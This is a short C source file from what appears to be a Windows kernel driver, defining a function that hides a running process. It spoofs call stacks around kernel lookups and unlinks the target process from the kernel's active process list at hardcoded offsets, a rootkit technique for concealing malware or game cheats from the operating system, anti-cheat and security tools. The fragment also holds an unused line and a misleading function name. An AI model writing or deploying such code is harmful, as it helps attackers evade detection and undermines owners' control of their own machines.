#include "process.h"


NTSTATUS HideProcess::HideFile(HideFileStruct x)
{
	SPOOF_FUNC;

	PEPROCESS proc;
	NTSTATUS result = ud_spoof(PsLookupProcessByProcessId)((HANDLE)x->process_id, &proc);
	if (result != STATUS_SUCCESS)
	{
		return STATUS_UNSUCCESSFUL;
	}
	else {
		LIST_ENTRY activeProcessLinks = *((LIST_ENTRY*)((CHAR*)proc + 0x448));
		activeProcessLinks.Blink->Flink = activeProcessLinks.Flink;
		activeProcessLinks.Flink->Blink = activeProcessLinks.Blink;

		char* imageFileName = (char*)((CHAR*)proc + 0x5a8);

		return STATUS_SUCCESS;
	}
}